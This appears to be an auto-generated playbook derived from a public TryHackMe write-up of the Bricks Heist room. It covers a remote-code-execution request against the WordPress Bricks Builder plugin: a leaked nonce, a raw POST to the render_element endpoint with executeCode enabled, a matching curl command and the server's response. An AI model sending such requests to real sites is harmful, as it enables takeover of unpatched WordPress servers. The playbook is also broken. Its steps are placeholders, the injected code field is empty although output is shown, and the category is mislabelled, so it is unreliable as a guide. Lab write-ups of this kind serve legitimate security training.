# TryHack3M: Bricks Heist

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-13DC7A1B14629088`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/tryhack3mbricksheist.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/tryhack3mbricksheist.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for TryHack3M: Bricks Heist.

## Concept

Public tryhackme write-up for TryHack3M: Bricks Heist.

## Objective

Reproduce the documented solution for TryHack3M: Bricks Heist and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

burpsuite, curl, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

var bricksData = ...,"nonce":"2ce88d6cd2",...
****

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** `POST /wp-json/bricks/v1/render_element HTTP/2
Host: bricks.thm
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
Content-Type: application/json
Content-Length: 154

{"postId": 1,"nonce": "2ce88d6cd2","element": {"name": "code","settings": {"executeCode": "true","code": ""}}}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl --path-as-is -i -s -k -X $'POST' \
    -H $'Host: bricks.thm' -H $'Accept-Language: en-GB,en-US;q=0.9,en;q=0.8' -H $'Content-Type: application/json' -H $'Content-Length: 154' \
    --data-binary $'{\"postId\": 1,\"nonce\": \"2ce88d6cd2\",\"element\": {\"name\": \"code\",\"settings\": {\"executeCode\": \"true\",\"code\": \"\"}}}' \
    $'https://bricks.thm/wp-json/bricks/v1/render_element'
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** HTTP/2 200 OK
X-Robots-Tag: noindex
Link: ; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Allow: POST
Content-Length: 56
Content-Type: application/json; charset=UTF-8
Date: Sun, 05 May 2024 08:45:42 GMT
Server: Apache

{"data":{"html":"Exception: \/data\/www\/default\nEND"}}

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/tryhack3mbricksheist.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/tryhack3mbricksheist.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
